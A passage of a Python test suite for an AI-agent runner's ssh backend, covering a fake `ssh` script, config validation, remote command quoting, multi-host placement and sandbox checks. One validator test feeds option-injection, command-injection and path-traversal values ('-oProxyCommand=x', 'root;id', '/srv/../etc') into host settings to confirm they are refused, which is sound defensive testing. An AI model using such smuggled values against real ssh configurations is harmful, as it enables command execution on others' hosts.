"""The ssh backend (runner slice R7b) against a fake `ssh` that runs the remote command here."""

from __future__ import annotations

import dataclasses
import os
import re
import shlex
import sys
from pathlib import Path
from typing import Any

import pytest
from conftest import fake_opencode
from maity_runner import capabilities, commands, config, supervisor, targets, tmux, tools, workspace
from maity_runner import cli as runner_cli
from maity_runner.asuser import Ssh, Unreachable
from test_supervisor import REPO, Clock, FakeTmux, Reports, placement, settle, states

CONFIG = """\
[hub]
url = "https://hub.example"
state_dir = "{root}/st"

[limits]
projects = ["oliver/maity"]
repositories = ["github.com/oliver-zehentleitner/*"]
max_agents = 4

[backend]
kind = "ssh"

[backend.ssh]
known_hosts = "{root}/known_hosts"
identity = "{root}/id_ed25519"

[[backend.ssh.hosts]]
name = "build-1"
address = "b1.lan"
user = "maity"
workspaces = "{root}/remote/ws"
max_agents = 1
agent_path = "{root}/remote/bin:/usr/bin:/bin"

[[backend.ssh.hosts]]
name = "build-2"
address = "b2.lan"
user = "maity"
port = 2222
workspaces = "{root}/remote/ws"
agent_path = "{root}/remote/bin:/usr/bin:/bin"

[harness.stub]
modes = ["supervised"]
"""


@pytest.fixture
def fake_ssh(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    """An `ssh` that logs its arguments, fails like an unreachable host (255) while
    `<root>/down-<address>` exists, and otherwise runs the remote command line with `sh -c`
    in a fake remote home."""
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    home = tmp_path / "remote" / "home"
    home.mkdir(parents=True)
    (tmp_path / "remote" / "bin").mkdir()
    # The host's own maity (targets.pin_maity finds it on agent_path): this checkout's. The
    # runner reads the agents' files through it (`maity runner limitread`) and makes their
    # scratch (`maity runner scratchop`): both are started straight away, since loading the
    # whole CLI on a busy machine outlasts what `settle` waits; a test of the host's own
    # install replaces it.
    maity = tmp_path / "remote" / "bin" / "maity"
    src = Path(__file__).resolve().parent.parent / "src"
    maity.write_text(
        "#!/bin/sh\n"
        'if [ "$1" = runner ] && [ "$2" = limitread ]; then shift 2; '
        f'PYTHONPATH={src} exec {sys.executable} -m maity.runner.limitread "$@"; fi\n'
        'if [ "$1" = runner ] && [ "$2" = scratchop ]; then shift 2; '
        f'PYTHONPATH={src} exec {sys.executable} -m maity.runner.scratchop "$@"; fi\n'
        f'PYTHONPATH={src} exec {sys.executable} -m maity "$@"\n'
    )
    maity.chmod(0o755)
    log = tmp_path / "ssh.log"
    script = bin_dir / "ssh"
    script.write_text(
        "#!/bin/sh\n"
        f'printf "%s\\n" "$*" >> {log}\n'
        'while [ "$1" != "--" ]; do last="$1"; shift; done\n'
        "shift\n"
        f'if [ -e "{tmp_path}/down-${{last#*@}}" ]; then\n'
        '  echo "ssh: connect to host ${last#*@} port 22: No route to host" >&2; exit 255\n'
        "fi\n"
        f'cd {home} && HOME={home} exec sh -c "$1"\n'
    )
    script.chmod(0o755)
    monkeypatch.setenv("PATH", f"{bin_dir}:{os.environ['PATH']}")
    return log


def load(tmp_path: Path) -> config.Config:
    path = tmp_path / "runner.toml"
    path.write_text(CONFIG.format(root=tmp_path))
    (tmp_path / "st").mkdir(mode=0o700, exist_ok=True)
    return config.load(path)


# --- configuration and the connection ---------------------------------------------------------


def test_the_ssh_backend_reads_its_hosts(tmp_path: Path) -> None:
    cfg = load(tmp_path)
    assert cfg.ssh is not None and cfg.local is None
    assert [h.name for h in cfg.ssh.hosts] == ["build-1", "build-2"]
    assert cfg.ssh.hosts[1].port == 2222 and cfg.ssh.hosts[0].max_agents == 1


@pytest.mark.parametrize(
    ("key", "value", "problem"),
    [
        ("address", '"-oProxyCommand=x"', "not a host name or address"),
        ("user", '"root;id"', "not a user name"),
        ("workspaces", '"relative/ws"', "not an absolute path"),
        ("workspaces", '"/srv/../etc"', "not an absolute path"),
        ("isolation", '"own_user"', "own_user is not supported by this version yet"),
        ("port", "0", "1 to 65535"),
    ],
)
def test_a_host_entry_that_could_change_the_command_is_refused(
    tmp_path: Path, key: str, value: str, problem: str
) -> None:
    text = CONFIG.format(root=tmp_path)
    marker = 'name = "build-1"\n'
    lines = [line for line in text.split(marker)[1].splitlines() if line.startswith(f"{key} =")]
    head, tail = text.split(marker, 1)
    tail = tail.replace(lines[0] + "\n", "", 1) if lines else tail
    path = tmp_path / "runner.toml"
    path.write_text(head + marker + f"{key} = {value}\n" + tail)
    with pytest.raises(config.ConfigError) as caught:
        config.load(path)
    assert any(problem in p for p in caught.value.problems), caught.value.problems


def test_two_hosts_with_one_name_are_refused(tmp_path: Path) -> None:
    path = tmp_path / "runner.toml"
    path.write_text(CONFIG.format(root=tmp_path).replace('"build-2"', '"build-1"'))
    with pytest.raises(config.ConfigError) as caught:
        config.load(path)
    assert "backend.ssh.hosts: the name 'build-1' is used twice" in caught.value.problems


def test_the_connection_trusts_only_the_runners_known_hosts(tmp_path: Path) -> None:
    host = Ssh(name="build-1", address="b1.lan", login="maity", port=2222,
               known_hosts=tmp_path / "known_hosts", identity=str(tmp_path / "key"),
               control_dir=tmp_path / "ssh")  # fmt: skip
    argv = host.argv(["test", "-d", "/srv/a b"], {"PATH": "/usr/bin"})
    options = argv[: argv.index("--")]
    expected = [
        "BatchMode=yes", "StrictHostKeyChecking=yes", "GlobalKnownHostsFile=/dev/null",
        f"UserKnownHostsFile={tmp_path / 'known_hosts'}", "IdentitiesOnly=yes",
    ]  # fmt: skip
    for option in expected:
        assert option in options
    assert "-a" in options and "-x" in options  # no agent or X11 forwarding
    assert options[-1] == "maity@b1.lan" and options[options.index("-p") + 1] == "2222"
    # One remote command line, every word quoted: a space or `;` stays inside its word.
    assert shlex.split(argv[-1]) == ["env", "PATH=/usr/bin", "test", "-d", "/srv/a b"]


def test_the_remote_command_quotes_an_exact_tmux_target_for_zsh(tmp_path: Path) -> None:
    # A host whose login shell is zsh would expand a bare `=maity_p_c:` (to the path of a
    # command `maity_p_c:`), which `shlex.quote` leaves bare.
    host = Ssh(name="build-1", address="b1.lan", login="maity", port=2222,
               known_hosts=tmp_path / "known_hosts", identity="agent",
               control_dir=tmp_path / "ssh")  # fmt: skip
    words = ["tmux", "-S", "/srv/tmux.sock", "kill-session", "-t", "=maity_p_c:"]
    command = host.argv(words)[-1]
    assert command.endswith(" -t '=maity_p_c:'")
    assert shlex.split(command) == words


def test_an_agent_identity_uses_no_key_file(tmp_path: Path) -> None:
    host = Ssh(name="b", address="b.lan", login="m", known_hosts=tmp_path / "k")
    assert "-i" not in host.ssh() and "IdentitiesOnly=yes" not in host.ssh()


def test_a_target_connects_and_finds_its_harnesses(tmp_path: Path, fake_ssh: Path) -> None:
    cfg = load(tmp_path)
    tool = tmp_path / "remote" / "bin" / "tmux"
    tool.write_text("#!/bin/sh\n")
    tool.chmod(0o755)
    target = targets.ssh_hosts(cfg)[0]
    target.connect(cfg.harnesses)
    home = tmp_path / "remote" / "home"
    assert target.agent_files == home / ".maity-runner"
    assert target.backend is not None and target.backend.socket == home / ".maity-runner/tmux.sock"
    assert target.probes["stub"].available
    assert "b1.lan" in fake_ssh.read_text()


def test_a_target_starts_the_hosts_maity_by_its_absolute_path(
    tmp_path: Path, fake_ssh: Path
) -> None:
    """Found once on agent_path when connecting: the hook and the loop start that file, not
    whatever `maity` comes first on a session's PATH."""
    from maity_runner import adapters

    cfg = load(tmp_path)
    target = targets.ssh_hosts(cfg)[0]
    target.connect(cfg.harnesses)
    host_maity = str(tmp_path / "remote" / "bin" / "maity")
    assert isinstance(target.as_user, Ssh) and target.as_user.maity_path == host_maity
    assert target.as_user.runner_module("loop") == [host_maity, "runner", "loop"]
    assert target.backend is not None and target.backend.as_user == target.as_user
    harness = config.Harness("claude-code", ("supervised",), "supervised")
    ctx = adapters.Context(
        placement={"placement_id": "plc-0003", "mode": "supervised"}, harness=harness,
        binary="/usr/bin/claude", clone=tmp_path / "ws" / "c", agent_dir=tmp_path / "a",
        grant=config.RepositoryGrant(), restart=config.Restart(), sandbox=True,
        as_user=target.as_user,
    )  # fmt: skip
    hook = adapters.claude_settings(ctx)["hooks"]["PreToolUse"][0]["hooks"][0]["command"]
    assert hook == f"{shlex.quote(host_maity)} runner plaincall || exit 2"


def test_a_host_without_maity_on_agent_path_is_refused(tmp_path: Path, fake_ssh: Path) -> None:
    cfg = load(tmp_path)
    (tmp_path / "remote" / "bin" / "maity").unlink()
    with pytest.raises(OSError, match="`maity` is not on agent_path"):
        targets.ssh_hosts(cfg)[0].connect(cfg.harnesses)


def test_an_unreachable_host_raises_unreachable(tmp_path: Path, fake_ssh: Path) -> None:
    cfg = load(tmp_path)
    (tmp_path / "down-b1.lan").touch()
    with pytest.raises(Unreachable):
        targets.ssh_hosts(cfg)[0].connect(cfg.harnesses)


# --- the supervisor across hosts ---------------------------------------------------------------


def remote_world(tmp_path: Path, fake_ssh: Path) -> Any:
    """Two connected ssh targets with fake tmux servers; the files go through the fake ssh."""
    cfg = load(tmp_path)
    found = {t.name: t for t in targets.ssh_hosts(cfg)}
    backends = {}
    for target in found.values():
        target.agent_files = tmp_path / "remote" / "home" / ".maity-runner"
        target.probes = {"stub": capabilities.Probe(None, None, None)}
        target.backend = backends[target.name] = FakeTmux(  # type: ignore[assignment]
            socket=target.agent_files / "tmux.sock"
        )
        target.reachable = True
    clock, reports, logs = Clock(), Reports(), list[str]()
    sup = supervisor.Supervisor(cfg, None, reports, logs.append, {}, now=clock, rand=lambda: 0.5,  # type: ignore[arg-type]
                                targets=found)  # fmt: skip
    return sup, backends, reports, clock, logs


def remote_clone(cfg: config.Config, host: str, n: int = 3) -> workspace.Workspace:
    assert cfg.ssh is not None
    place = workspace.locate(cfg.ssh.hosts[0].workspaces, "maity", f"agent-{n}", host)
    (place.path / ".git" / "maity").mkdir(parents=True)
    (place.path / ".git" / "config").write_text(f'[remote "origin"]\n\turl = {REPO}.git\n')
    (place.path / ".git" / "maity" / "credential").write_text("mty1.crd-x.y")
    workspace.record(cfg.state_dir, place, f"agt-{n}", f"plc-000{n}")
    return place


def test_a_placement_on_a_host_runs_there(tmp_path: Path, fake_ssh: Path) -> None:
    sup, backends, reports, _, _ = remote_world(tmp_path, fake_ssh)
    remote_clone(sup.cfg, "build-2")
    sup.update([placement(target="build-2")])
    settle(sup)
    assert [name for name, _, _ in backends["build-2"].started] == ["maity_maity_agent-3"]
    assert not backends["build-1"].started
    argv = backends["build-2"].started[0][1]
    assert argv[:3] == ["maity", "runner", "stub"]  # the host's maity, not this interpreter
    body = reports.sent[-1][1]
    assert body["target"] == "build-2" and body["state"] == "starting"
    hint = sup.targets["build-2"].attach_hint("maity_maity_agent-3")
    assert hint.startswith("ssh -t -p 2222 maity@b2.lan 'tmux -S ")
    assert sup.records["plc-0003"].session_hint == (hint if len(hint) <= 200 else None)
    assert sup.actual()[0]["target"] == "build-2"


def test_a_clone_record_is_keyed_by_its_host(tmp_path: Path, fake_ssh: Path) -> None:
    sup, _, _, _, _ = remote_world(tmp_path, fake_ssh)
    place = remote_clone(sup.cfg, "build-2")
    assert f"build-2:{place.path}" in workspace.records(sup.cfg.state_dir)
    other = workspace.locate(place.path.parent.parent, "maity", "agent-3", "build-1")
    with pytest.raises(workspace.Refused):  # the same path on another host is not recorded
        workspace.inspect(sup.cfg, other, REPO, "agt-3", None, sup.targets["build-1"].as_user)


def test_without_a_target_the_first_host_with_a_free_slot_is_used_and_kept(
    tmp_path: Path, fake_ssh: Path
) -> None:
    sup, backends, reports, _, _ = remote_world(tmp_path, fake_ssh)
    remote_clone(sup.cfg, "build-1", 3)
    remote_clone(sup.cfg, "build-2", 4)
    sup.update([placement(3)])
    settle(sup)
    assert backends["build-1"].started  # build-1 first, and it takes one agent
    sup.update([placement(3), placement(4)])
    settle(sup)
    assert [n for n, _, _ in backends["build-2"].started] == ["maity_maity_agent-4"]
    assert sup.records["plc-0003"].target == "build-1"
    assert sup.records["plc-0004"].target == "build-2"


def test_a_target_the_runner_does_not_have_is_refused(tmp_path: Path, fake_ssh: Path) -> None:
    sup, _, reports, _, _ = remote_world(tmp_path, fake_ssh)
    sup.update([placement(target="build-9")])
    settle(sup)
    assert states(reports)[-1] == ("failed", "harness_refused", "target_unknown")


def test_an_unreachable_host_keeps_its_agents_state_and_is_advertised(
    tmp_path: Path, fake_ssh: Path
) -> None:
    sup, backends, reports, clock, logs = remote_world(tmp_path, fake_ssh)
    patches: list[dict[str, Any]] = []

    class Client(Reports):
        def call(self, method: str, path: str, body: Any = None, **kwargs: Any) -> Any:
            if method == "PATCH":
                patches.append(body["capabilities"])
                return {}
            return super().call(method, path, body=body)

    sup.client = Client()
    sup.capabilities = capabilities.build(sup.cfg, {}, targets=list(sup.targets.values()))
    remote_clone(sup.cfg, "build-2")
    sup.update([placement(target="build-2")])
    settle(sup)
    clock.now += 30
    sup.tick()
    sent = len(sup.client.sent)

    def down() -> Any:
        raise Unreachable("ssh: connect to host b2.lan port 2222: No route to host")

    backends["build-2"].sessions = down
    clock.now += 5
    sup.tick()
    entry = next(t for t in patches[-1]["targets"] if t["name"] == "build-2")
    assert entry["reachable"] is False and entry["unreachable_since"] is not None
    assert len(sup.client.sent) == sent  # no report: the last state stands
    assert sup.records["plc-0003"].state == "running"
    assert any("target build-2: unreachable" in line for line in logs)
    clock.now += 300  # five minutes later, the agent still runs there
    sup.tick()
    del backends["build-2"].sessions
    clock.now += 5
    sup.tick()
    entry = next(t for t in patches[-1]["targets"] if t["name"] == "build-2")
    assert entry["reachable"] is True and entry["unreachable_since"] is None
    assert backends["build-2"].started[0][0] == "maity_maity_agent-3"
    assert len(backends["build-2"].started) == 1  # not started again: it never stopped


def test_capabilities_list_one_target_per_host(tmp_path: Path, fake_ssh: Path) -> None:
    sup, _, _, _, _ = remote_world(tmp_path, fake_ssh)
    sup.targets["build-1"].reachable = False
    caps = capabilities.build(sup.cfg, {}, targets=list(sup.targets.values()))
    assert caps["backend"] == "ssh"
    assert [(t["name"], t["max_agents"], t["reachable"]) for t in caps["targets"]] == [
        ("build-1", 1, False), ("build-2", 4, True),
    ]  # fmt: skip
    assert caps["targets"][0]["isolation"] == {
        "kind": "shared_user", "user": "maity", "runner_separate": True
    }  # fmt: skip
    assert caps["harnesses"][0]["targets"] == ["build-1", "build-2"]


# --- operator commands ---------------------------------------------------------------------------


def test_check_reports_an_unreachable_host_and_checks_the_other(
    tmp_path: Path, fake_ssh: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    load(tmp_path)
    (tmp_path / "known_hosts").write_text("")
    (tmp_path / "id_ed25519").write_text("")
    (tmp_path / "id_ed25519").chmod(0o600)
    (tmp_path / "remote" / "ws").mkdir(parents=True)
    for tool in ("tmux", "git", "maity"):
        script = tmp_path / "remote" / "bin" / tool
        script.write_text("#!/bin/sh\n")
        script.chmod(0o755)
    (tmp_path / "down-b1.lan").touch()
    code = runner_cli.main(["check", "--offline", "--config", str(tmp_path / "runner.toml")])
    out = capsys.readouterr().out
    assert code == 1
    assert "build-1: cannot reach build-1" in out
    assert "ok     build-2: reached, host key known" in out
    assert "ok     build-2: tmux found on agent_path" in out
    assert f"ok     build-2: workspaces {tmp_path / 'remote' / 'ws'}" in out
    code = runner_cli.main(["check", "--offline", "--target", "build-2",
                     "--config", str(tmp_path / "runner.toml")])  # fmt: skip
    assert "build-1" not in capsys.readouterr().out


def test_check_warns_opencode_is_unsandboxed_on_an_ssh_host(tmp_path: Path, fake_ssh: Path) -> None:
    # The ssh backend also accepts [harness.opencode]; an opencode agent there runs any command
    # as the remote agents' user and opencode has no OS sandbox the runner switches on.
    # `_check_host` keeps the ok line and adds the no-sandbox warning, with the generic wording
    # (an ssh host has no local layout) (docs/runners.md#opencode-grok, tsk-nynpvag9zvhh).
    path = tmp_path / "runner.toml"
    path.write_text(CONFIG.format(root=tmp_path) + '\n[harness.opencode]\nmodels = ["xai/grok"]\n')
    (tmp_path / "st").mkdir(mode=0o700, exist_ok=True)
    (tmp_path / "remote" / "ws").mkdir(parents=True)
    fake_opencode(tmp_path / "remote" / "bin" / "opencode", "0.5.3")
    cfg = config.load(path)
    target = targets.ssh_hosts(cfg)[1]
    report = commands.Report()
    commands._check_host(report, cfg, target)
    ok = [t for level, t in report.lines if level == "ok" and "harness opencode" in t]
    assert ok and "(0.5.3)" in ok[0], report.lines
    # The flag probe runs on the host too (tsk-daa6e0gfncg0).
    assert "build-2: harness opencode: `opencode run` takes the supervised start's flags" in ok
    warning = [t for level, t in report.lines if level == "warn" and "harness opencode" in t]
    assert len(warning) == 1, report.lines
    assert warning[0].startswith("build-2: harness opencode: no OS sandbox")
    assert "an agent can run any command as the agents' user" in warning[0]
    assert "under layout single" not in warning[0]
    assert "docs/runners.md#opencode-grok" in warning[0] and "tsk-nynpvag9zvhh" in warning[0]


@pytest.mark.parametrize(
    ("track", "managed"), [("checked", False), ("newest", False), ("checked", True)]
)
def test_check_names_the_way_back_for_a_newer_claude_code_on_an_ssh_host(
    tmp_path: Path, fake_ssh: Path, monkeypatch: pytest.MonkeyPatch, track: str, managed: bool
) -> None:
    """The runner manages no tool on an ssh host: above the checked version the warning says
    to install it by hand, or to keep it with `track = "newest"`, where it is only a note.
    So too for a harness marked managed (`install`, `update = "daily"`) with the checked
    version kept in the runner's tools: the host's line names no local rollback. The
    configuration refuses install and update on an ssh backend today; the host check does
    not lean on that."""
    monkeypatch.setitem(capabilities.CHECKED, "claude-code", "2.1.325")
    path = tmp_path / "runner.toml"
    path.write_text(CONFIG.format(root=tmp_path) + f'\n[harness.claude-code]\ntrack = "{track}"\n')
    (tmp_path / "st").mkdir(mode=0o700, exist_ok=True)
    (tmp_path / "remote" / "ws").mkdir(parents=True)
    claude = tmp_path / "remote" / "bin" / "claude"
    claude.write_text("#!/bin/sh\necho '2.1.330 (Claude Code)'\n")
    claude.chmod(0o755)
    cfg = config.load(path)
    if managed:  # the runner's own Claude Code: above the checked one, the checked one kept
        harness = dataclasses.replace(cfg.harnesses["claude-code"], install=True, update="daily")
        cfg = dataclasses.replace(cfg, harnesses={**cfg.harnesses, "claude-code": harness},
                                  tools_dir=tmp_path / "tools")  # fmt: skip
        kept = tools.ToolState(version="2.1.330", previous_version="2.1.325")
        tools.save(cfg.tools_dir, "claude-code", kept)
    report = commands.Report()
    commands._check_host(report, cfg, targets.ssh_hosts(cfg)[1])
    said = [(level, t) for level, t in report.lines if "2.1.325" in t and "2.1.330" in t]
    ((level, text),) = said
    assert text.startswith("build-2: harness claude-code: "), text
    if track == "checked":
        assert level == "warn" and "install 2.1.325 yourself" in text, text
        assert "rollback" not in text and "the runner's update" not in text, text
        assert 'or set track = "newest" to keep it' in text
    else:
        assert level == "note" and "takes it unchecked" in text, text


def test_check_names_what_lies_under_the_workspaces_root_on_an_ssh_host(
    tmp_path: Path, fake_ssh: Path
) -> None:
    """Per host, from what `check` read there: the remote home, the host's agent_path and the
    Claude Code binary found on it must not lie under the host's workspaces root, which a
    Claude Code sandbox hides. The paths are the host's and are compared by their text, a `..`
    segment folded; the line names the host."""
    path = tmp_path / "runner.toml"
    path.write_text(CONFIG.format(root=tmp_path) + "\n[harness.claude-code]\n")
    (tmp_path / "st").mkdir(mode=0o700, exist_ok=True)
    ws = tmp_path / "remote" / "ws"
    ws.mkdir(parents=True)
    claude = tmp_path / "remote" / "bin" / "claude"
    claude.write_text("#!/bin/sh\necho '2.1.325 (Claude Code)'\n")
    claude.chmod(0o755)
    cfg = config.load(path)
    target = targets.ssh_hosts(cfg)[1]
    report = commands.Report()
    commands._check_host(report, cfg, target)
    said = [(lvl, t) for lvl, t in report.lines if "the workspaces root" in t]
    wanted = (f"build-2: harness claude-code: nothing a session needs lies under the workspaces "
              f"root {ws}, which is hidden from its commands")  # fmt: skip
    assert said == [("ok", wanted)]
    # The binary under the root, reached through an agent_path entry with a `..` segment.
    (ws / "tools").mkdir()
    (tmp_path / "remote" / "none").mkdir()
    claude.rename(ws / "tools" / "claude")
    dotted = f"{tmp_path}/remote/bin:/usr/bin:/bin:{tmp_path}/remote/none/../ws/tools"
    report = commands.Report()
    commands._check_host(report, cfg, dataclasses.replace(target, agent_path=dotted))
    ((level, text),) = [(lvl, t) for lvl, t in report.lines if "the workspaces root" in t]
    assert level == "error" and text.startswith("build-2: harness claude-code: "), text
    assert f"the agent_path entry {tmp_path}/remote/none/../ws/tools" in text, text
    assert "the harness binary" in text and "harness_refused" in text, text


def test_check_compares_a_configured_binary_path_where_none_was_found_on_an_ssh_host(
    tmp_path: Path, fake_ssh: Path
) -> None:
    """Where the host has no Claude Code at the configured place, `check` still compares a
    `binary` configured as a path with the host's workspaces root, by its text, as it does on
    this machine: under the root it is named; outside it, or given as a bare name, it is not."""
    (tmp_path / "st").mkdir(mode=0o700, exist_ok=True)
    ws = tmp_path / "remote" / "ws"
    ws.mkdir(parents=True)
    path = tmp_path / "runner.toml"

    def said(binary: str) -> tuple[list[tuple[str, str]], list[str]]:
        path.write_text(CONFIG.format(root=tmp_path)
                        + f'\n[harness.claude-code]\nbinary = "{binary}"\n')  # fmt: skip
        cfg = config.load(path)
        report = commands.Report()
        commands._check_host(report, cfg, targets.ssh_hosts(cfg)[1])
        missing = [t for _, t in report.lines if "binary not found" in t]
        return [(lvl, t) for lvl, t in report.lines if "the workspaces root" in t], missing

    lines, missing = said(f"{ws}/tools/claude")
    assert missing == ["build-2: harness claude-code: binary not found"]
    ((level, text),) = lines
    assert level == "error" and text.startswith("build-2: harness claude-code: "), text
    assert f"the harness binary {ws}/tools/claude lies under the workspaces root {ws}" in text
    lines, missing = said(f"{tmp_path}/remote/opt/claude")
    assert missing and [level for level, _ in lines] == ["ok"], lines
    lines, missing = said("claude")
    assert missing and [level for level, _ in lines] == ["ok"], lines


@pytest.mark.parametrize(
    ("hooks_off", "version"), [(False, "2.1.325"), (True, "2.1.325"), (False, "2.1.40")]
)
def test_check_says_the_worktree_guard_on_an_ssh_host_and_names_its_leftovers(
    tmp_path: Path, fake_ssh: Path, hooks_off: bool, version: str
) -> None:
    """Per host: the guard as configured, or a warning where the host's settings switch hooks
    off; and per clone the runner recorded on that host, a registered worktree (which stops
    maity's git) told from a bare directory under `.claude/worktrees/` (which does not).
    Another host's clone, an empty `.git/worktrees` (the sandbox's placeholder) and a `.claude`
    that is a link are not named. Nothing is removed."""
    path = tmp_path / "runner.toml"
    path.write_text(CONFIG.format(root=tmp_path) + "\n[harness.claude-code]\n")
    (tmp_path / "st").mkdir(mode=0o700, exist_ok=True)
    (tmp_path / "remote" / "ws").mkdir(parents=True)
    claude = tmp_path / "remote" / "bin" / "claude"
    claude.write_text(f"#!/bin/sh\necho '{version} (Claude Code)'\n")
    claude.chmod(0o755)
    if hooks_off:
        (tmp_path / "remote" / "home" / ".claude").mkdir()
        settings = tmp_path / "remote" / "home" / ".claude" / "settings.json"
        settings.write_text('{"allowManagedHooksOnly": true}')
    ws = tmp_path / "remote" / "ws" / "prj-1"
    names = ("bare", "registered", "linked", "clean", "elsewhere")
    clones = {name: ws / name for name in names}
    (clones["bare"] / ".claude" / "worktrees" / "agent-x").mkdir(parents=True)
    (clones["registered"] / ".git" / "worktrees" / "agent-z").mkdir(parents=True)
    (ws / "target" / "worktrees" / "agent-w").mkdir(parents=True)
    clones["linked"].mkdir()
    (clones["linked"] / ".claude").symlink_to(ws / "target", target_is_directory=True)
    (clones["clean"] / ".git" / "worktrees").mkdir(parents=True)
    (clones["elsewhere"] / ".git" / "worktrees" / "agent-y").mkdir(parents=True)
    for name in names:
        host = "build-1" if name == "elsewhere" else "build-2"
        place = workspace.Workspace(clones[name], "prj-1", name, host)
        workspace.record(tmp_path / "st", place, "agt", f"plc-{name}")
    cfg = config.load(path)
    target = targets.ssh_hosts(cfg)[1]
    report = commands.Report()
    commands._check_host(report, cfg, target)
    guard = [(lvl, t) for lvl, t in report.lines if "WorktreeCreate" in t]
    if hooks_off or version != "2.1.325":
        ((level, text),) = guard
        assert level == "warn" and text.startswith("build-2: harness claude-code: ")
        why = "sets allowManagedHooksOnly" if hooks_off else "version 2.1.40 is older than 2.1.50"
        assert why in text and "denies remain" in text
    else:
        assert guard == [("ok", f"build-2: {commands.WORKTREES_OFF}")], report.lines
    found = {t.split()[2]: (lvl, t) for lvl, t in report.lines if t.startswith("build-2: clone ")}
    assert set(found) == {str(clones["bare"]), str(clones["registered"])}, report.lines
    level, text = found[str(clones["bare"])]
    assert level == "warn" and "leftover directory under .claude/worktrees/" in text
    assert "does not stop maity's git" in text and "placement's next start" in text
    level, text = found[str(clones["registered"])]
    assert level == "warn" and "git worktree registration (.git/worktrees)" in text
    assert "maity runs no git there" in text and "leaves any other for a person" in text
    assert (clones["bare"] / ".claude" / "worktrees" / "agent-x").is_dir()  # read-only
    assert (clones["registered"] / ".git" / "worktrees" / "agent-z").is_dir()


@pytest.mark.parametrize(
    ("extra", "level"),
    [("", "warn"), ("\nrequire_sandbox = true", "error")],
)
def test_check_refuses_opencode_on_an_ssh_host_when_a_sandbox_is_required(
    tmp_path: Path, fake_ssh: Path, extra: str, level: str
) -> None:
    # opencode has no OS sandbox the runner switches on, so every placement is unsandboxed. Like
    # claude-code and antigravity, `require_sandbox = true` under [harness.opencode] turns
    # `_check_host`'s residual-risk warning into an error; without it it only warns.
    path = tmp_path / "runner.toml"
    path.write_text(
        CONFIG.format(root=tmp_path) + f'\n[harness.opencode]\nmodels = ["xai/grok"]{extra}\n'
    )
    (tmp_path / "st").mkdir(mode=0o700, exist_ok=True)
    (tmp_path / "remote" / "ws").mkdir(parents=True)
    fake_opencode(tmp_path / "remote" / "bin" / "opencode", "0.5.3")
    cfg = config.load(path)
    target = targets.ssh_hosts(cfg)[1]
    report = commands.Report()
    commands._check_host(report, cfg, target)
    found = [
        (lvl, t) for lvl, t in report.lines if "harness opencode" in t and "no OS sandbox" in t
    ]
    assert len(found) == 1, report.lines
    assert found[0][0] == level, report.lines


@pytest.mark.parametrize("seccomp", ["ok", "no_seccomp"])
def test_check_names_the_host_on_its_claude_code_seccomp_and_probe_lines(
    tmp_path: Path, fake_ssh: Path, monkeypatch: pytest.MonkeyPatch, seccomp: str
) -> None:
    """On an ssh host the preflight, the probe, the socket-settings and the probe-record lines
    carry the `<host>: ` prefix; the probe runs with the host's binary and agent_path and is
    kept under the host's name."""
    from maity import state

    path = tmp_path / "runner.toml"
    path.write_text(CONFIG.format(root=tmp_path) + "\n[harness.claude-code]\n")
    (tmp_path / "st").mkdir(mode=0o700, exist_ok=True)
    (tmp_path / "remote" / "ws").mkdir(parents=True)
    cfg = config.load(path)
    target = targets.ssh_hosts(cfg)[1]
    found = {h: capabilities.Probe(None, None, None) for h in cfg.harnesses}
    found["claude-code"] = capabilities.Probe("/r/bin/claude", "2.1.329", None)
    monkeypatch.setattr(
        targets, "probe_remote", lambda as_user, harnesses, path: (found, {"claude-code": True},
                                                                    set())  # fmt: skip
    )
    answers = {
        "ok": capabilities.ClaudeSeccomp("ok", "arm64"),
        "no_seccomp": capabilities.ClaudeSeccomp("no_seccomp", "x64", "no Seccomp line"),
    }
    monkeypatch.setattr(capabilities, "claude_seccomp", lambda as_user: answers[seccomp])
    monkeypatch.setattr(capabilities, "claude_hooks_off", lambda as_user: None)
    monkeypatch.setattr(capabilities, "claude_socket_settings", lambda as_user: None)
    asked: list[tuple[str, str]] = []

    def probe(binary: str, agent_path: str, as_user: object) -> capabilities.SocketProbe:
        asked.append((binary, agent_path))
        return capabilities.SocketProbe("ok")

    monkeypatch.setattr(capabilities, "claude_socket_probe", probe)
    report = commands.Report()
    commands._check_host(report, cfg, target)
    # Paths left out: the test's temporary directory is named after the test.
    words = ("seccomp", "probe", "Unix socket")
    mine = [(level, text) for level, text in report.lines
            if any(word in re.sub(r"/\S*", "", text) for word in words)]  # fmt: skip
    assert mine and all(text.startswith("build-2: harness claude-code: ") for _, text in mine)
    if seccomp == "ok":
        assert ("ok", "build-2: harness claude-code: seccomp for blocking Unix sockets: machine "
                "arm64, kernel seccomp filtering present") in mine  # fmt: skip
        probed = "build-2: harness claude-code: probe run: Unix socket blocking applied"
        assert ("ok", probed) in mine
        assert asked == [("/r/bin/claude", target.agent_path)]
        kept = state.load_state(cfg.state_dir, name=capabilities.PROBE_FILE)
        assert kept == {"build-2": "2.1.329"}
    else:
        assert [level for level, text in mine if "seccomp" in re.sub(r"/\S*", "", text)] == [
            "error"
        ]
        assert asked == []
        assert any(level == "error" and "probe has not passed" in text for level, text in mine)


@pytest.mark.parametrize("unclean", ["claude_hooks_off", "claude_socket_settings"])
def test_check_runs_no_probe_on_a_host_whose_settings_refuse_a_start(
    tmp_path: Path, fake_ssh: Path, monkeypatch: pytest.MonkeyPatch, unclean: str
) -> None:
    """The hook and socket settings are read first; while either refuses every sandboxed start
    the headless probe does not run, and no pass is kept (an older one is forgotten)."""
    from maity import state

    path = tmp_path / "runner.toml"
    path.write_text(CONFIG.format(root=tmp_path) + "\n[harness.claude-code]\n")
    (tmp_path / "st").mkdir(mode=0o700, exist_ok=True)
    (tmp_path / "remote" / "ws").mkdir(parents=True)
    cfg = config.load(path)
    target = targets.ssh_hosts(cfg)[1]
    found = {h: capabilities.Probe(None, None, None) for h in cfg.harnesses}
    found["claude-code"] = capabilities.Probe("/r/bin/claude", "2.1.329", None)
    monkeypatch.setattr(
        targets, "probe_remote", lambda as_user, harnesses, path: (found, {"claude-code": True},
                                                                    set())  # fmt: skip
    )
    monkeypatch.setattr(
        capabilities, "claude_seccomp", lambda as_user: capabilities.ClaudeSeccomp("ok", "x64")
    )
    monkeypatch.setattr(capabilities, "claude_hooks_off", lambda as_user: None)
    monkeypatch.setattr(capabilities, "claude_socket_settings", lambda as_user: None)
    monkeypatch.setattr(capabilities, unclean, lambda as_user: "~/.claude/settings.json sets x")

    def probe(*args: object) -> capabilities.SocketProbe:
